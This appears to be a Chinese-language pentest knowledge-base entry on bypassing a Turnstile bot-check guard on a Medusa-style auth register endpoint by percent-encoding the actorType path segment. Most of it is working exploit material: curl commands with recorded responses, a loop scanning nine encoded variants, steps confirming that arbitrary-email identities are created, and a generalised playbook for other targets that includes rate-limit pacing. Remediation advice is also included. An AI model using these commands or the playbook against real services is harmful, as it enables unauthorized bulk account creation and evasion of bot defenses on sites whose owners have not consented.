# 守卫按「原始未解码 URL 串」匹配 vs 路由按「解码后参数」取值 —— 百分号编码单段即整体绕过人机校验

> 一句话：**守卫看到 `%63ustomer`，业务拿到 `customer`。任何不等于守卫字面量的等价写法都能穿过去。**

本文档以 Medusa 风格 `/auth/{actorType}/emailpass/register` 上的 Cloudflare Turnstile 守卫为实测样本，
但招式与判据对所有「先做路径字符串匹配、再交给框架路由」的守卫（WAF / 风控中间件 / 人机校验前置层 / 租户或角色白名单）通用。

---

## 一、前置条件

- 无需任何账号、Cookie、Turnstile token。
- 能直连 API 边缘（实测 Cloudflare 前置，普通出口即可，不需要特殊网络）。
- **curl 必须带 `--path-as-is`（否则 curl 会自行归一化路径）和 `--noproxy '*'`（否则代理会改写响应体）。**
- 限速：同前缀路由通常共用一个 IP 桶。实测 **≥4.3s/请求 零 429**；突发 10~12 次才开始 429。换 IP 不如降速。

## 二、三步定机制（先定性再绕，别一上来就乱编码）

### 步骤 1｜基线：明文路径被守卫拦在 handler 之前

```bash
API=https://<API-HOST>
J='Content-Type: application/json'
curl -sS --noproxy '*' --path-as-is -X POST "$API/auth/customer/emailpass/register" \
  -H "$J" -d '{"email":"p0@example.com","password":"<REDACTED>"}'
```
```http
HTTP/2 403   Content-Length: 79
{"type":"not_allowed","message":"Please complete the bot check and try again."}
```
要点：**空 body / 完全不传 body 也是同一个 403**（实测同形）⇒ 守卫在 body 解析之前，
不是「先校验参数再报 400」。若空 body 返回 400，说明守卫在 handler 之后，本打法形态要改写。

### 步骤 2｜核心：只编码 actorType 的首字符即可穿过去

```bash
curl -sS --noproxy '*' --path-as-is -X POST "$API/auth/%63ustomer/emailpass/register" \
  -H "$J" -d '{"email":"p1@example.com","password":"<REDACTED>"}'
```
```http
HTTP/2 200   Content-Length: 423
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."}
```
解 payload（无需密钥）：
```json
{"actor_id":"","actor_type":"customer","auth_identity_id":"authid_01M718FDWWD95VV1YAXWTT3N7S",
 "auth_provider":"emailpass","mfa_enabled":false,"mfa_challenge_completed_at":null,...}
```
`%63` = `c`。**只改了一个字符的表示法，守卫就完全不命中。**

### 步骤 3｜决定性对照：守卫根本没执行（不是"校验通过"）

同一个假 token，打两条路径：

```bash
# 编码路径：假 token 被完全忽略
curl -sS --noproxy '*' --path-as-is -X POST "$API/auth/%63ustomer/emailpass/register" -H "$J" \
  -H 'x-turnstile-token: XXXX.DUMMY.XXXX' -d '{"email":"p2@example.com","password":"<REDACTED>"}'
# → HTTP 200 {"token":"eyJ..."}

# 明文路径：同一假 token 被真的送去 siteverify 并失败
curl -sS --noproxy '*' --path-as-is -X POST "$API/auth/customer/emailpass/register" -H "$J" \
  -H 'x-turnstile-token: XXXX.DUMMY.XXXX' -d '{"email":"p3@example.com","password":"<REDACTED>"}'
# → HTTP 403  Content-Length: 84
#   {"type":"not_allowed","message":"Bot check failed. Refresh the page and try again."}
```

**文案跃迁**：`Please complete the bot check`（没收到 token）→ `Bot check failed`（收到但校验失败）
⇒ 明文路径确实读取该头并送 Turnstile 服务端校验；编码路径**压根没进守卫**，该头被完全忽略。
这是「绕过」与「猜对 token」的分水岭，必须做。

## 三、机制定位的三条对照（用来判断缝隙只在参数段）

| 对照 | 请求 | 结果 | 说明 |
|---|---|---|---|
| 大写、不编码 | `POST /auth/Customer/emailpass/register` | **403** 同一句 bot check | 守卫是**大小写不敏感**，不是大小写敏感 → 排除了"只是大小写绕过" |
| 编码字面量段 | `POST /auth/customer/emailpass/%72egister` | **404** `<pre>Cannot POST /auth/customer/emailpass/%72egister</pre>` | Express 对**字面量段按原始串精确匹配**，不解码 |
| 三处双斜杠 / 编码字面量段组合 | `POST /auth/%63ustomer/emailpass/%72egister` | 404 | 同一结论 |

结论：**只有 `:actorType` 这种参数段会在 handler 内被 `decodeURIComponent`** ⇒ 缝隙精确地落在参数段上。
（若目标所有段都是字面量路由，则本打法不成立，改去看 `%2f`/`;`/`..;/` 之类的框架归一化差异。）

## 四、等价变体（一次全扫，证明不是单点巧合）

同一窗口、间隔 4.3s、逐条实测：

```bash
for p in \
  '/auth/%63ustomer/emailpass/register' \
  '/auth/%43ustomer/emailpass/register' \
  '/auth/cust%6fmer/emailpass/register' \
  '/auth/%63%75%73%74%6f%6d%65%72/emailpass/register' \
  '/auth/%2563ustomer/emailpass/register' \
  '/auth/customer;/emailpass/register' \
  '/auth/customer%2e/emailpass/register' \
  '/auth/%63ustomer/emailpass/register/' \
  '/auth/%63ustomer/emailpass/register?x=1' ; do
  printf '%-52s ' "$p"
  curl -sS --noproxy '*' --path-as-is -o /tmp/b -w '%{http_code} %{size_download}\n' \
    -X POST "$API$p" -H "$J" -d '{"email":"pv'$RANDOM'@example.com","password":"<REDACTED>"}'
done
```

实测（**8 种写法 + 2 个尾缀变体全 200**）：

| 写法 | 状态 | 页长 | JWT 里的 actor_type |
|---|---|---|---|
| `/auth/%63ustomer/...` | 200 | 423 | `customer` |
| `/auth/%43ustomer/...` | 200 | 423 | `Customer` |
| `/auth/cust%6fmer/...` | 200 | 423 | `customer` |
| `/auth/%63%75%73%74%6f%6d%65%72/...` | 200 | 423 | `customer` |
| `/auth/%2563ustomer/...`（双编码） | 200 | 425 | `%63ustomer`（只解一层，原样透传） |
| `/auth/customer;/...`（分号，**无需编码**） | 200 | 424 | `customer;` |
| `/auth/customer%2e/...` | 200 | 424 | `customer.` |
| `/auth/%63ustomer/.../`（编码 + 尾斜杠） | 200 | 423 | `customer` |
| `/auth/%63ustomer/...?x=1`（编码 + query） | 200 | 423 | `customer` |

两条重要推论：
1. **actorType 段完全没有白名单与规范化**：分号、点、双编码都能原样进入签发出来的 JWT。
2. **`;` 这种"无需编码"的变体也能过** ⇒ 说明守卫的匹配不是严格的整串相等，而是"前缀/包含"或"去参数后仍不等"的宽松比较；任何与字面量不完全相同的写法都值得试。

阳性对照（证明当前 IP 没被限流）：`/auth/user/emailpass/register` → 200|417、`/auth/%75ser/emailpass/register` → 200|417。

## 五、危害判定：register 是真落库，不是空票

```bash
# L1 首次注册
POST /auth/%63ustomer/emailpass/register {"email":E,"password":Pw1}  → 200 authid=X
# L2 同邮箱同口令再打
POST /auth/%63ustomer/emailpass/register {"email":E,"password":Pw1}  → 200 且 authid 与 L1 完全相同（幂等，未新建）
# L3 同邮箱换口令
POST /auth/%63ustomer/emailpass/register {"email":E,"password":Pw2}  → 401 {"type":"unauthorized","message":"Identity with email already exists"}
# L4 换 actorType 再换口令
POST /auth/user/emailpass/register        {"email":E,"password":Pw2}  → 401 同一文案
# L5 反向确认掌控权：用编码路由建的账号，走正常登录口
POST /auth/customer/emailpass {"email":E,"password":Pw1}             → 200 签发 customer token
```

⇒ 验证者**无需过人机校验，即可为任意邮箱建立并掌控 customer identity**（register 幂等、不覆盖已有口令）。
危害面 = 身份预置 / 注册阻断 / 后续钓鱼与凭据验证的落脚点。

## 六、危害上限（必做，否则定级会虚高）

实测边界（全部阴性）：

```bash
# 拿上面的 customer token
curl -sS --noproxy '*' -X POST "$API/store/customers" -H "Authorization: Bearer $T" -H "$J" \
  -H 'x-publishable-api-key: pk_fake' -d '{"email":"x@example.com","first_name":"a","last_name":"b"}'
# → 400 {"type":"not_allowed","message":"A valid publishable key is required to proceed with the request"}
#   （pk 门在鉴权之前，且假 key 无效 → /store/* 全不可用）

curl -sS --noproxy '*' -H "Authorization: Bearer $T" "$API/admin/orders"   # → 401 {"message":"Unauthorized"}
curl -sS --noproxy '*' -X POST "$API/auth/session" -H "Authorization: Bearer $T"
# → 200，Set-Cookie connect.sid=...，但 body user.actor_id 仍 ""
#   （identity 进了会话，actor 仍为空）

# 主站侧注入：用该 token 当 cookie 打业务页
GET https://<MAIN-SITE>/api/me?_apg_jwt=$T          # → {"customer":null}（与不带 cookie 完全相同）
GET https://<MAIN-SITE>/checkout?_apg_jwt=$T        # → 仍 307 → /login?next=%2Fcheckout
GET https://<MAIN-SITE>/api/checkout/status         # 无 cookie "unauthorized" → 带 token "none"
```

⇒ 授权层按 **`actor_id` 非空 + 库中真实 actor 记录** 判定；光有合法 `actor_type=customer` 的空 actor token
进不去 `/store`、`/admin`，也未打通 0 元下单。
**因此本类缺陷定级 medium，不是"一步接管账号"。**
但它是现成跳板：任何按 `actor_type`（而非 `actor_id`）判权的下游服务、新上线接口、或只解 payload 做前端门控的面会被直接打穿；
同时也是对身份体系的可信度污染（可伪造"我是平台注册用户"的合法签名凭据）。

## 七、判据清单（四条同时成立才算成立）

| # | 观测 | 含义 |
|---|---|---|
| a | 明文路径注册 → 403 `Please complete the bot check`，且空 body 同样 403 | 守卫在 handler 之前 |
| b | 编码参数段 → 200 + 合法 JWT，payload 角色/参数等于解码后的值 | 守卫与路由的口径不一致 |
| c | 同一假 token：编码路径 200 / 明文路径 403 且文案变为 `Bot check failed` | 编码路径**没进守卫**（不是校验通过） |
| d | 编码字面量段 → 404；大写不编码 → 仍 403 | 缝隙只在参数段；守卫大小写不敏感 |

## 八、同类目标怎么套（泛化打法）

1. **找守卫**：任何会返回统一 `not_allowed / bot check / 拒绝访问 / 请完成验证` 的 JSON 或 403 页。
2. **找参数段**：路径里形如 `/{role}/`、`/{tenant}/`、`/{actorType}/`、`/{version}/` 这种由后端动态取值的段。
3. **只编码这一个段的第一个字符**（`c` → `%63`），其余原样。
4. **三对照**：大写不编码（判大小写敏感性）、编码字面量段（判缝隙位置）、假 token 双打（判守卫是否执行）。
5. **等价变体**：`%XX` 首字符、全段 `%XX`、双编码 `%25XX`、`;`、`%2e`、尾斜杠、query 尾缀。
6. **落库验证**：同邮箱同口令重打（幂等）、换口令重打（`Identity with email already exists`）—— 证明真写库而不是纯签发。
7. **收尾定级**：拿 token 打真实业务面，`401/400` 说明只是拿到票，`200` 才是真的进门。

## 九、修复建议

1. 守卫**不要对原始 URL 做字符串匹配**：统一在 `decodeURIComponent` + 规范化（折叠多重编码、去 `;`/`%2e`/尾斜杠）之后，用**解析出的路由参数**做判断；
2. 或把守卫下沉到路由组/中间件层，按**路由标识**（route id / handler name）而不是 URL 文本挂载 —— 路径写法变化不影响覆盖；
3. `actorType` 这类参数做**白名单枚举校验**（`^[a-z]+$` 且 ∈ 已知集合），非法值直接 400，不要原样进 JWT；
4. 多段路由中凡是由用户控制、又被业务反序列化成角色的字段，一律服务端映射，不取 URL 原文。

## 十、证伪条件（任一成立则本结论不成立，实测均反向）

- `/auth/%63ustomer/...` 返回 403（守卫先解码再比较）→ 实测 200；
- `/auth/Customer/...` 返回 200（守卫大小写敏感）→ 实测 403；
- 编码路径带假 token 返回 `Bot check failed`（守卫仍执行）→ 实测 200；
- L3 换口令返回 200（identity 未落库）→ 实测 401 `already exists`；
- 主站 `/checkout` 带 token 变 200 或 `/api/me` 出现 customer → 实测均未变。

## 十一、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 编码后仍 403，文案仍 `Please complete` | 守卫可能已改为解码后比较；或目标前置 CDN 先把 `%63` 归一化了 → 用 `--path-as-is` 直连源站复测 |
| 编码后 404 | 你编码的是**字面量段**而不是参数段；换参数段 |
| 全站 403 且文案不是应用层 JSON | 打到了 WAF/CDN 挑战页；确认直连、看响应头 server/cf-ray |
| 429 | 同前缀共用一个 IP 桶；把间隔拉到 ≥4.3s |
| 走代理后响应体异常/变成 `Connection Established` | `--noproxy '*'` 直连 |
| 注册返回 400 `Identity with email already exists` | 邮箱已被占（这本身也证明 register 不覆盖口令） |

## 十二、本条目与既有条目的关系（别重复踩）

- **kb#997 `aiprimego-actortype-register-routes-missing-turnstile-path-s`**：同一目标的**另一种**绕过 —— 换 `actorType` 段（`/auth/admin/...`）走**没挂守卫**的路由。
  与本条并集才是全貌：那边是"守卫挂漏了"，本条是"守卫挂了但比对口径错"。两条互不替代，修复方案也不同。
- **kb#649 `express-财务维护门-503-finance_maintenance-尾斜杠路由绕过打法`**：同族打法（中间件看 A、路由看 B），可用于维护门/开关类前置拦截。
- 本条的通用价值在于判据：**大写不编码仍被拦 + 编码字面量段 404 + 假 token 双打文案跃迁**，三条足以把"编码绕过"与"猜对 token""假门"彻底区分开。